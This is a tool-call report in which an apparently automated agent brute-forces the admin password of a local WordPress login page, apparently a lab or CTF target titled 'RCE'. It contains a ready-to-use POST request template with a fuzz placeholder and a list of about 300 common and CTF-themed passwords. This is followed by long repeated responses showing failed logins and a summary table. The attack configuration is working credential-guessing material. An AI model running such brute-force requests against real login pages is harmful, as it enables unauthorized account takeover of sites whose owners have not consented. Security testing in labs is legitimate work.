# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mq63x7t0Tjpm5wlb57BcOeBi1O
- **Identifier**: wp_login_brute3

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
exclude-code: "200"
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 300
method: GET
packet: "POST /wp-login.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: wordpress_test_cookie=WP%20Cookie%20check\r\n\r\nlog=admin&pwd={{params(pwd)}}&wp-submit=Log+In&redirect_to=http%3A%2F%2Flocalhost%2Fwp-admin%2F&testcookie=1"
query: {}
redirect-times: 3
runtime_id: d3b52d09-e3d2-4a79-86d2-b79f466c1a0c
timeout: 10
variables:
    pwd:
        - "12345678"
        - "123456789"
        - "1234567890"
        - "12345"
        - "1234567"
        - abc123
        - monkey
        - dragon
        - sunshine
        - princess
        - welcome
        - welcome1
        - master
        - football
        - baseball
        - superman
        - batman
        - trustno1
        - shadow
        - michael
        - jessica
        - hunter
        - ranger
        - buster
        - soccer
        - hockey
        - killer
        - george
        - sexy
        - andrew
        - charlie
        - jordan
        - harley
        - freedom
        - whatever
        - qazwsx
        - chocolate
        - liverpool
        - tequila
        - starwars
        - pass
        - passw0rd
        - p@ssw0rd
        - P@ssw0rd
        - Admin123
        - admin1
        - administrator
        - wpadmin
        - wordpress1
        - rce
        - rce123
        - flag
        - flag123
        - test
        - test123
        - guest
        - user
        - root123
        - toor
        - secret
        - secret123
        - changeme
        - letmein1
        - iloveyou
        - asdfgh
        - zxcvbn
        - qwe123
        - 1q2w3e4r
        - 1qaz2wsx
        - qwerty123
        - abc123456
        - default
        - docker
        - mysql
        - apache
        - wpuser
        - wppassword
        - siteadmin
        - superadmin
        - admin2024
        - admin2026
        - pass123
        - pass1234
        - password1
        - password123
        - abcd1234
        - summer2024
        - winter2024
        - wordpress2024
        - Hello123
        - hello123
        - testpassword
        - testing123
        - dev123
        - dev123456
        - demo
        - demo123
        - example
        - example123
        - sample
        - sample123
        - local
        - local123
        - localhost
        - "123123"
        - "112233"
        - "121212"
        - "666666"
        - "888888"
        - "999999"
        - "12341234"
        - aaaaaa
        - abcabc
        - qweqwe
        - asdasd
        - zxczxc
        - rootroot
        - adminadmin
        - testtest
        - qwertyuiop
        - asdfghjkl
        - 1q2w3e
        - 123qwe
        - a123456
        - 123abc
        - 1a2b3c
        - password2024
        - wp-admin
        - wpsite
        - sandbox
        - hackme
        - ctf
        - ctf123
        - pwn
        - pwned
        - hacker
        - exploit
        - security
        - insecure
        - vulnerable
        - unsafe
        - notsecure
        - n0tsecure
        - s3cret
        - adm1n
        - passwOrd
        - Password1
        - Password12
        - Password1234
        - wp123456
        - wordpress123
        - wordpress1234
        - adminpass
        - adminpassword
        - Passw0rd!
        - Admin@123
        - admin#123
        - Rce@123
        - root@123
        - flag{test}
        - hello
        - hola
        - espana
        - chile
        - wordpress.
        - 1234qwer
        - zaq12wsx
        - p@ssword
        - Password!
        - 1234!@#$
        - 1234abcd
        - abcd@1234
        - admin@2024
        - rce@2024
        - wp@123
        - wp!123
        - s3cr3t
        - s3cr3t!
        - T3st1234
        - T3st!ng
        - Secur3
        - S3cure
        - Insecure1
        - Passw0rd123
        - Chile123
        - Wordpress!
        - Wordpress1
        - W0rdpress
        - W0rdpress1
        - wordpress2026
        - "2026"
        - "2024"
        - "2023"
        - "2022"
        - "1234554321"
        - "987654321"
        - "0987654321"
        - password2026
        - admin2025
        - test2024
        - test2026
        - flag2024
        - flag2026
        - root2024
        - root2026
        - user123
        - user1234
        - users
        - admin1234
        - admin12345
        - 123admin
        - admin@2026
        - password!
        - pässwörd
        - P4ssw0rd
        - P4ssword
        - Test123!
        - Test1234
        - Testing1
        - Demo123!
        - devpass
        - devpassword
        - localpass
        - passwd
        - password,
        - password.
        - "1"
        - "12"
        - "123"
        - "1234"
        - "12"
        - "1234567890"
        - q
        - a
        - z
        - x
        - abc
        - abcd
        - abcde
        - abcdef
        - testpass
        - test1234
        - test12345
        - testadmin
        - testuser
        - adminuser
        - superuser
        - supersecret
        - sup3rs3cret
        - rootpassword
        - rootpass
        - r00t
        - r00tpass
        - flagme
        - flagme123
        - getflag
        - getflag123
        - ctf2024
        - ctf2026
        - pwnme
        - pwnme123
        - hacker123
        - hackme123
        - exploit123
        - security123
        - insecure123
        - wordpress-test
        - wptest
        - wptest123
        - dockerpass
        - dockertest
        - "12345678910"
        - password1234
        - letmein!
        - letmein123
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 275,
  "items": [
    {
      "artifact_error": null,
      "body_size": 9488,
      "duration_ms": 48,
      "filter_reason": "excluded-code",
      "filtered": true,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/wp-login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /wp-login.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: wordpress_test_cookie=WP%20Cookie%20check\r\nContent-Length: 101\r\n\r\nlog=admin\u0026pwd=12345678\u0026wp-submit=Log+In\u0026redirect_to=http%3A%2F%2Flocalhost%2Fwp-admin%2F\u0026testcookie=1",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 301,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:05:57 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nExpires: Wed, 11 Jan 1984 05:00:00 GMT\r\nCache-Control: no-cache, must-revalidate, max-age=0, no-store, private\r\nSet-Cookie: wordpress_test_cookie=WP%20Cookie%20check; path=/; HttpOnly\r\nX-Frame-Options: SAMEORIGIN\r\nContent-Security-Policy: frame-ancestors 'self';\r\nReferrer-Policy: strict-origin-when-cross-origin\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 9468\r\n\r\n\u003c!DOCTYPE html\u003e\n\t\u003chtml lang=\"es-CL\"\u003e\n\t\u003chead\u003e\n\t\u003cmeta http-equiv=\"Content-Type\" content=\"text/html; charset=UTF-8\" /\u003e\n\t\u003ctitle\u003eIniciar sesión \u0026lsaquo; RCE \u0026#8212; WordPress\u003c/title\u003e\n\t\u003cmeta name='robots' content='max-image-preview:large, noindex, noarchive' /\u003e\n\u003clink rel='stylesheet' href='http://localhost/wp-admin/load-styles.php?c=0\u0026amp;dir=ltr\u0026amp;load%5Bchunk_0%5D=dashicons,buttons,forms,l10n,wp-base-styles,wp-tooltip,login\u0026amp;ver=7.1.5' media='all' /\u003e\n\t\u003cmeta name='referrer' content='strict-origin-when-cross-origin' /\u003e\n\t\t\u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\" /\u003e\n\t\t\u003c/head\u003e\n\t\u003cbody class=\"login no-js login-action-login wp-core-ui admin-color-modern locale-es-cl\"\u003e\n\t\u003cscript\u003e\ndocument.body.className = document.body.className.replace('no-js','js');\n\u003c/script\u003e\n\n\t\t\t\t\u003ch1 class=\"screen-reader-text\"\u003eIniciar sesión\u003c/h1\u003e\n\t\t\t\u003cdiv id=\"login\"\u003e\n\t\t\u003ch1 role=\"presentation\" class=\"wp-login-logo\"\u003e\u003ca href=\"https://wordpress.org/\"\u003eFunciona con WordPress\u003c/a\u003e\u003c/h1\u003e\n\t\u003cdiv id=\"login_error\" class=\"notice notice-error\"\u003e\u003cp\u003e\u003cstrong\u003eError\u003c/strong\u003e: la contraseña que has introducido para el nombre de usuario \u003cstrong\u003eadmin\u003c/strong\u003e no es correcta. \u003ca href=\"http://localhost/wp-login.php?action=lostpassword\"\u003e¿Olvidaste tu contraseña?\u003c/a\u003e\u003c/p\u003e\u003c/div\u003e\n\t\t\u003cform name=\"loginform\" id=\"loginform\" action=\"http://localhost/wp-login.php\" method=\"post\"\u003e\n\t\t\t\u003cp\u003e\n\t\t\t\t\u003clabel for=\"user_login\"\u003eNombre de usuario o correo electrónico\u003c/label\u003e\n\t\t\t\t\u003cinput type=\"text\" name=\"log\" id=\"user_login\" aria-describedby=\"login_error\" class=\"input ltr\" value=\"admin\" size=\"20\" autocapitalize=\"off\" autocomplete=\"username\" required=\"required\" /\u003e\n\t\t\t\u003c/p\u003e\n\n\t\t\t\u003cdiv class=\"user-pass-wrap\"\u003e\n\t\t\t\t\u003clabel for=\"user_pass\"\u003eContraseña\u003c/label\u003e\n\t\t\t\t\u003cdiv class=\"wp-pwd\"\u003e\n\t\t\t\t\t\u003cinput type=\"password\" name=\"pwd\" id=\"user_pass\" aria-describedby=\"login_error\" class=\"input password-input ltr\" value=\"\" size=\"20\" autocomplete=\"current-password\" spellcheck=\"false\" required=\"required\" /\u003e\n\t\t\t\t\t\u003cbutton type=\"button\" class=\"button button-secondary wp-hide-pw hide-if-no-js\" data-toggle=\"0\" aria-label=\"Mostrar clave\"\u003e\n\t\t\t\t\t\t\u003cspan class=\"dashicons dashicons-visibility\" aria-hidden=\"true\"\u003e\u003c/span\u003e\n\t\t\t\t\t\u003c/button\u003e\n\t\t\t\t\u003c/div\u003e\n\t\t\t\u003c/div\u003e\n\t\t\t\t\t\t\t\t\t\u003cp class=\"forgetmenot\"\u003e\n\t\t\t\t\u003cinput name=\"rememberme\" type=\"checkbox\" id=\"rememberme\" value=\"forever\"  /\u003e\n\t\t\t\t\u003clabel for=\"rememberme\"\u003eRecuérdame\u003c/label\u003e\n\t\t\t\t\u003cspan class=\"wp-tooltip wp-is-toggletip\"\u003e\n\t\t\t\t\u003cbutton aria-haspopup=\"dialog\" aria-label=\"Ayuda\" class=\"wp-tooltip__toggle\" popovertarget=\"rememberme-help-toggletip\" type=\"button\"\u003e\u003cspan aria-hidden=\"true\" class=\"dashicons dashicons-editor-help\"\u003e\u003c/span\u003e\u003c/button\u003e\n\t\t\t\t\u003cspan popover=\"auto\" id=\"rememberme-help-toggletip\" class=\"wp-tooltip__bubble\" role=\"dialog\" aria-label=\"Ayuda\" tabindex=\"-1\" autofocus\u003e\u003cspan id=\"rememberme-help-toggletip-text\" class=\"wp-tooltip__text\"\u003eSi seleccionas “Recuérdame”, se alarga el tiempo que pasa hasta que se te pida que vuelvas a iniciar sesión en este dispositivo. Para mantener tu cuenta segura, usa esta opción solo en tus dispositivos personales.\u003c/span\u003e\u003cbutton type=\"button\" class=\"wp-tooltip__close\" popovertarget=\"rememberme-help-toggletip\" popovertargetaction=\"hide\" aria-label=\"Cerrar\"\u003e\u003cspan class=\"dashicons dashicons-no-alt\" aria-hidden=\"true\"\u003e\u003c/span\u003e\u003c/button\u003e\u003c/span\u003e\u003c/span\u003e\t\t\t\u003c/p\u003e\n\t\t\t\u003cp class=\"submit\"\u003e\n\t\t\t\t\u003cinput type=\"submit\" name=\"wp-submit\" id=\"wp-submit\" class=\"button button-primary button-large\" value=\"Iniciar sesión\" /\u003e\n\t\t\t\t\t\t\t\t\t\u003cinput type=\"hidden\" name=\"redirect_to\" value=\"http://localhost/wp-admin/\" /\u003e\n\t\t\t\t\t\t\t\t\t\u003cinput type=\"hidden\" name=\"testcookie\" value=\"1\" /\u003e\n\t\t\t\u003c/p\u003e\n\t\t\u003c/form\u003e\n\n\t\t\t\t\t\u003cp id=\"nav\"\u003e\n\t\t\t\t\u003ca class=\"wp-login-lost-password\" href=\"http://localhost/wp-login.php?action=lostpassword\"\u003e¿Olvidaste tu contraseña?\u003c/a\u003e\t\t\t\u003c/p\u003e\n\t\t\t\u003cscript\u003e\nfunction wp_attempt_focus() {setTimeout( function() {try {d = document.getElementById( \"user_pass\" ); d.value = \"\";d.focus(); d.select();} catch( er ) {}}, 200);}\nwp_attempt_focus();\nif ( typeof wpOnload === 'function' ) { wpOnload() }\n\u003c/script\u003e\n\t\t\u003cp id=\"backtoblog\"\u003e\n\t\t\t\u003ca href=\"http://localhost/\"\u003e\u0026larr; Ir a RCE\u003c/a\u003e\t\t\u003c/p\u003e\n\t\t\t\u003c/div\u003e\n\t\t\t\t\u003cdiv class=\"language-switcher\"\u003e\n\t\t\t\t\u003cform id=\"language-switcher\" method=\"get\"\u003e\n\n\t\t\t\t\t\u003clabel for=\"language-switcher-locales\"\u003e\n\t\t\t\t\t\tIdioma\u003cspan class=\"dashicons dashicons-translation\" aria-hidden=\"true\"\u003e\u003c/span\u003e\n\t\t\t\t\t\u003c/label\u003e\n\n\t\t\t\t\t\u003cselect name=\"wp_lang\" id=\"language-switcher-locales\"\u003e\u003coption value=\"en_US\" lang=\"en\" data-installed=\"1\"\u003eEnglish (United States)\u003c/option\u003e\n\u003coption value=\"es_CL\" lang=\"es\" selected='selected' data-installed=\"1\"\u003eEspañol de Chile\u003c/option\u003e\u003c/select\u003e\n\t\t\t\t\t\n\t\t\t\t\t\n\t\t\t\t\t\n\t\t",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-189843856.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:05:57 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nExpires: Wed, 11 Jan 1984 05:00:00 GMT\r\nCache-Control: no-cache, must-revalidate, max-age=0, no-store, private\r\nSet-Cookie: wordpress_test_cookie=WP%20Cookie%20check; path=/; HttpOnly\r\nX-Frame-Options: SAMEORIGIN\r\nContent-Security-Policy: frame-ancestors 'self';\r\nReferrer-Policy: strict-origin-when-cross-origin\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 9468\r\n\r\n\u003c!DOCTYPE html\u003e\n\t\u003chtml lang=\"es-CL\"\u003e\n\t\u003chead\u003e\n\t\u003cmeta http-equiv=\"Content-Type\" content=\"text/html; charset=UTF-8\" /\u003e\n\t\u003ctitle\u003eIniciar sesión \u0026lsaquo; RCE \u0026#8212; WordPress\u003c/title\u003e\n\t\u003cmeta name='robots' content='max-image-preview:large, noindex, noarchive' /\u003e\n\u003clink rel='stylesheet' href='http://localhost/wp-admin/load-styles.php?c=0\u0026amp;dir=ltr\u0026amp;load%5Bchunk_0%5D=dashicons,buttons,forms,l10n,wp-base-styles,wp-tooltip,login\u0026amp;ver=7.1.5' media='all' /\u003e\n\t\u003cmeta name='referrer' content='strict-origin-when-cross-origin' /\u003e\n\t\t\u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\" /\u003e\n\t\t\u003c/head\u003e\n\t\u003cbody class=\"login no-js login-action-login wp-core-ui admin-color-modern locale-es-cl\"\u003e\n\t\u003cscript\u003e\ndocument.body.className = document.body.className.replace('no-js','js');\n\u003c/script\u003e\n\n\t\t\t\t\u003ch1 class=\"screen-reader-text\"\u003eIniciar sesión\u003c/h1\u003e\n\t\t\t\u003cdiv id=\"login\"\u003e\n\t\t\u003ch1 role=\"presentation\" class=\"wp-login-logo\"\u003e\u003ca href=\"https://wordpress.org/\"\u003eFunciona con WordPress\u003c/a\u003e\u003c/h1\u003e\n\t\u003cdiv id=\"login_error\" class=\"notice notice-error\"\u003e\u003cp\u003e\u003cstrong\u003eError\u003c/strong\u003e: la contraseña que has introducido para el nombre de usuario \u003cstrong\u003eadmin\u003c/strong\u003e no es correcta. \u003ca href=\"http://localhost/wp-login.php?action=lostpassword\"\u003e¿Olvidaste tu contraseña?\u003c/a\u003e\u003c/p\u003e\u003c/div\u003e\n\t\t\u003cform name=\"loginform\" id=\"loginform\" action=\"http://localhost/wp-login.php\" method=\"post\"\u003e\n\t\t\t\u003cp\u003e\n\t\t\t\t\u003clabel for=\"user_login\"\u003eNombre de usuario o correo electrónico\u003c/label\u003e\n\t\t\t\t\u003cinput type=\"text\" name=\"log\" id=\"user_login\" aria-describedby=\"login_error\" class=\"input ltr\" value=\"admin\" size=\"20\" autocapitalize=\"off\" autocomplete=\"username\" required=\"required\" /\u003e\n\t\t\t\u003c/p\u003e\n\n\t\t\t\u003cdiv class=\"user-pass-wrap\"\u003e\n\t\t\t\t\u003clabel for=\"user_pass\"\u003eContraseña\u003c/label\u003e\n\t\t\t\t\u003cdiv class=\"wp-pwd\"\u003e\n\t\t\t\t\t\u003cinput type=\"password\" name=\"pwd\" id=\"user_pass\" aria-describedby=\"login_error\" class=\"input password-input ltr\" value=\"\" size=\"20\" autocomplete=\"current-password\" spellcheck=\"false\" required=\"required\" /\u003e\n\t\t\t\t\t\u003cbutton type=\"button\" class=\"button button-secondary wp-hide-pw hide-if-no-js\" data-toggle=\"0\" aria-label=\"Mostrar clave\"\u003e\n\t\t\t\t\t\t\u003cspan class=\"dashicons dashicons-visibility\" aria-hidden=\"true\"\u003e\u003c/span\u003e\n\t\t\t\t\t\u003c/button\u003e\n\t\t\t\t\u003c/div\u003e\n\t\t\t\u003c/div\u003e\n\t\t\t\t\t\t\t\t\t\u003cp class=\"forgetmenot\"\u003e\n\t\t\t\t\u003cinput name=\"rememberme\" type=\"checkbox\" id=\"rememberme\" value=\"forever\"  /\u003e\n\t\t\t\t\u003clabel for=\"rememberme\"\u003eRecuérdame\u003c/label\u003e\n\t\t\t\t\u003cspan class=\"wp-tooltip wp-is-toggletip\"\u003e\n\t\t\t\t\u003cbutton aria-haspopup=\"dialog\" aria-label=\"Ayuda\" class=\"wp-tooltip__toggle\" popovertarget=\"rememberme-help-toggletip\" type=\"button\"\u003e\u003cspan aria-hidden=\"true\" class=\"dashicons dashicons-editor-help\"\u003e\u003c/span\u003e\u003c/button\u003e\n\t\t\t\t\u003cspan popover=\"auto\" id=\"rememberme-help-toggletip\" class=\"wp-tooltip__bubble\" role=\"dialog\" aria-label=\"Ayuda\" tabindex=\"-1\" autofocus\u003e\u003cspan id=\"rememberme-help-toggletip-text\" class=\"wp-tooltip__text\"\u003eSi seleccionas “Recuérdame”, se alarga el tiempo que pasa hasta que se te pida que vuelvas a iniciar sesión en este dispositivo. Para mantener tu cuenta segura, usa esta opción solo en tus dispositivos personales.\u003c/span\u003e\u003cbutton type=\"button\" class=\"wp-tooltip__close\" popovertarget=\"rememberme-help-toggletip\" popovertargetaction=\"hide\" aria-label=\"Cerrar\"\u003e\u003cspan class=\"dashicons dashicons-no-alt\" aria-hidden=\"true\"\u003e\u003c/span\u003e\u003c/button\u003e\u003c/span\u003e\u003c/span\u003e\t\t\t\u003c/p\u003e\n\t\t\t\u003cp class=\"submit\"\u003e\n\t\t\t\t\u003cinput type=\"submit\" name=\"wp-submit\" id=\"wp-submit\" class=\"button button-primary button-large\" value=\"Iniciar sesión\" /\u003e\n\t\t\t\t\t\t\t\t\t\u003cinput type=\"hidden\" name=\"redirect_to\" value=\"http://localhost/wp-admin/\" /\u003e\n\t\t\t\t\t\t\t\t\t\u003cinput type=\"hidden\" name=\"testcookie\" value=",
      "response_received": true,
      "response_size": 9981,
      "response_truncated": true,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32828/wp-login.php"
    },
    {
      "artifact_error": null,
      "body_size": 9488,
      "duration_ms": 57,
      "filter_reason": "excluded-code",
      "filtered": true,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/wp-login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /wp-login.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: wordpress_test_cookie=WP%20Cookie%20check\r\nContent-Length: 102\r\n\r\nlog=admin\u0026pwd=123456789\u0026wp-submit=Log+In\u0026redirect_to=http%3A%2F%2Flocalhost%2Fwp-admin%2F\u0026testcookie=1",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 302,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:05:57 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nExpires: Wed, 11 Jan 1984 05:00:00 GMT\r\nCache-Control: no-cache, must-revalidate, max-age=0, no-store, private\r\nSet-Cookie: wordpress_test_cookie=WP%20Cookie%20check; path=/; HttpOnly\r\nX-Frame-Options: SAMEORIGIN\r\nContent-Security-Policy: frame-ancestors 'self';\r\nReferrer-Policy: strict-origin-when-cross-origin\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 9468\r\n\r\n\u003c!DOCTYPE html\u003e\n\t\u003chtml lang=\"es-CL\"\u003e\n\t\u003chead\u003e\n\t\u003cmeta http-equiv=\"Content-Type\" content=\"text/html; charset=UTF-8\" /\u003e\n\t\u003ctitle\u003eIniciar sesión \u0026lsaquo; RCE \u0026#8212; WordPress\u003c/title\u003e\n\t\u003cmeta name='robots' content='max-image-preview:large, noindex, noarchive' /\u003e\n\u003clink rel='stylesheet' href='http://localhost/wp-admin/load-styles.php?c=0\u0026amp;dir=ltr\u0026amp;load%5Bchunk_0%5D=dashicons,buttons,forms,l10n,wp-base-styles,wp-tooltip,login\u0026amp;ver=7.1.5' media='all' /\u003e\n\t\u003cmeta name='referrer' content='strict-origin-when-cross-origin' /\u003e\n\t\t\u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\" /\u003e\n\t\t\u003c/head\u003e\n\t\u003cbody class=\"login no-js login-action-login wp-core-ui admin-color-modern locale-es-cl\"\u003e\n\t\u003cscript\u003e\ndocument.body.className = document.body.className.replace('no-js','js');\n\u003c/script\u003e\n\n\t\t\t\t\u003ch1 class=\"screen-reader-text\"\u003eIniciar sesión\u003c/h1\u003e\n\t\t\t\u003cdiv id=\"login\"\u003e\n\t\t\u003ch1 role=\"presentation\" class=\"wp-login-logo\"\u003e\u003ca href=\"https://wordpress.org/\"\u003eFunciona con WordPress\u003c/a\u003e\u003c/h1\u003e\n\t\u003cdiv id=\"login_error\" class=\"notice notice-error\"\u003e\u003cp\u003e\u003cstrong\u003eError\u003c/strong\u003e: la contraseña que has introducido para el nombre de usuario \u003cstrong\u003eadmin\u003c/strong\u003e no es correcta. \u003ca href=\"http://localhost/wp-login.php?action=lostpassword\"\u003e¿Olvidaste tu contraseña?\u003c/a\u003e\u003c/p\u003e\u003c/div\u003e\n\t\t\u003cform name=\"loginform\" id=\"loginform\" action=\"http://localhost/wp-login.php\" method=\"post\"\u003e\n\t\t\t\u003cp\u003e\n\t\t\t\t\u003clabel for=\"user_login\"\u003eNombre de usuario o correo electrónico\u003c/label\u003e\n\t\t\t\t\u003cinput type=\"text\" name=\"log\" id=\"user_login\" aria-describedby=\"login_error\" class=\"input ltr\" value=\"admin\" size=\"20\" autocapitalize=\"off\" autocomplete=\"username\" required=\"required\" /\u003e\n\t\t\t\u003c/p\u003e\n\n\t\t\t\u003cdiv class=\"user-pass-wrap\"\u003e\n\t\t\t\t\u003clabel for=\"user_pass\"\u003eContraseña\u003c/label\u003e\n\t\t\t\t\u003cdiv class=\"wp-pwd\"\u003e\n\t\t\t\t\t\u003cinput type=\"password\" name=\"pwd\" id=\"user_pass\" aria-describedby=\"login_error\" class=\"input password-input ltr\" value=\"\" size=\"20\" autocomplete=\"current-password\" spellcheck=\"false\" required=\"required\" /\u003e\n\t\t\t\t\t\u003cbutton type=\"button\" class=\"button button-secondary wp-hide-pw hide-if-no-js\" data-toggle=\"0\" aria-label=\"Mostrar clave\"\u003e\n\t\t\t\t\t\t\u003cspan class=\"dashicons dashicons-visibility\" aria-hidden=\"true\"\u003e\u003c/span\u003e\n\t\t\t\t\t\u003c/button\u003e\n\t\t\t\t\u003c/div\u003e\n\t\t\t\u003c/div\u003e\n\t\t\t\t\t\t\t\t\t\u003cp class=\"forgetmenot\"\u003e\n\t\t\t\t\u003cinput name=\"rememberme\" type=\"checkbox\" id=\"rememberme\" value=\"forever\"  /\u003e\n\t\t\t\t\u003clabel for=\"rememberme\"\u003eRecuérdame\u003c/label\u003e\n\t\t\t\t\u003cspan class=\"wp-tooltip wp-is-toggletip\"\u003e\n\t\t\t\t\u003cbutton aria-haspopup=\"dialog\" aria-label=\"Ayuda\" class=\"wp-tooltip__toggle\" popovertarget=\"rememberme-help-toggletip\" type=\"button\"\u003e\u003cspan aria-hidden=\"true\" class=\"dashicons dashicons-editor-help\"\u003e\u003c/span\u003e\u003c/button\u003e\n\t\t\t\t\u003cspan popover=\"auto\" id=\"rememberme-help-toggletip\" class=\"wp-tooltip__bubble\" role=\"dialog\" aria-label=\"Ayuda\" tabindex=\"-1\" autofocus\u003e\u003cspan id=\"rememberme-help-toggletip-text\" class=\"wp-tooltip__text\"\u003eSi seleccionas “Recuérdame”, se alarga el tiempo que pasa hasta que se te pida que vuelvas a iniciar sesión en este dispositivo. Para mantener tu cuenta segura, usa esta opción solo en tus dispositivos personales.\u003c/span\u003e\u003cbutton type=\"button\" class=\"wp-tooltip__close\" popovertarget=\"rememberme-help-toggletip\" popovertargetaction=\"hide\" aria-label=\"Cerrar\"\u003e\u003cspan class=\"dashicons dashicons-no-alt\" aria-hidden=\"true\"\u003e\u003c/span\u003e\u003c/button\u003e\u003c/span\u003e\u003c/span\u003e\t\t\t\u003c/p\u003e\n\t\t\t\u003cp class=\"submit\"\u003e\n\t\t\t\t\u003cinput type=\"submit\" name=\"wp-submit\" id=\"wp-submit\" class=\"button button-primary button-large\" value=\"Iniciar sesión\" /\u003e\n\t\t\t\t\t\t\t\t\t\u003cinput type=\"hidden\" name=\"redirect_to\" value=\"http://localhost/wp-admin/\" /\u003e\n\t\t\t\t\t\t\t\t\t\u003cinput type=\"hidden\" name=\"testcookie\" value=\"1\" /\u003e\n\t\t\t\u003c/p\u003e\n\t\t\u003c/form\u003e\n\n\t\t\t\t\t\u003cp id=\"nav\"\u003e\n\t\t\t\t\u003ca class=\"wp-login-lost-password\" href=\"http://localhost/wp-login.php?action=lostpassword\"\u003e¿Olvidaste tu contraseña?\u003c/a\u003e\t\t\t\u003c/p\u003e\n\t\t\t\u003cscript\u003e\nfunction wp_attempt_focus() {setTimeout( function() {try {d = document.getElementById( \"user_pass\" ); d.value = \"\";d.focus(); d.select();} catch( er ) {}}, 200);}\nwp_attempt_focus();\nif ( typeof wpOnload === 'function' ) { wpOnload() }\n\u003c/script\u003e\n\t\t\u003cp id=\"backtoblog\"\u003e\n\t\t\t\u003ca href=\"http://localhost/\"\u003e\u0026larr; Ir a RCE\u003c/a\u003e\t\t\u003c/p\u

... [truncated 1393352 tokens, 3688303 bytes and 9928 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

 Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
2 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
3 | /wp-login.php | 200 | 9488 | 63ms | excluded-code
4 | /wp-login.php | 200 | 9488 | 40ms | excluded-code
5 | /wp-login.php | 200 | 9488 | 72ms | excluded-code
6 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
7 | /wp-login.php | 200 | 9488 | 42ms | excluded-code
8 | /wp-login.php | 200 | 9488 | 64ms | excluded-code
9 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
10 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
11 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
12 | /wp-login.php | 200 | 9488 | 42ms | excluded-code
13 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
14 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
15 | /wp-login.php | 200 | 9488 | 64ms | excluded-code
16 | /wp-login.php | 200 | 9488 | 66ms | excluded-code
17 | /wp-login.php | 200 | 9488 | 67ms | excluded-code
18 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
19 | /wp-login.php | 200 | 9488 | 69ms | excluded-code
20 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
21 | /wp-login.php | 200 | 9488 | 63ms | excluded-code
22 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
23 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
24 | /wp-login.php | 200 | 9488 | 83ms | excluded-code
25 | /wp-login.php | 200 | 9488 | 82ms | excluded-code
26 | /wp-login.php | 200 | 9488 | 79ms | excluded-code
27 | /wp-login.php | 200 | 9488 | 83ms | excluded-code
28 | /wp-login.php | 200 | 9488 | 76ms | excluded-code
29 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
30 | /wp-login.php | 200 | 9488 | 37ms | excluded-code
31 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
32 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
33 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
34 | /wp-login.php | 200 | 9488 | 63ms | excluded-code
35 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
36 | /wp-login.php | 200 | 9488 | 38ms | excluded-code
37 | /wp-login.php | 200 | 9488 | 42ms | excluded-code
38 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
39 | /wp-login.php | 200 | 9488 | 43ms | excluded-code
40 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
41 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
42 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
43 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
44 | /wp-login.php | 200 | 9488 | 77ms | excluded-code
45 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
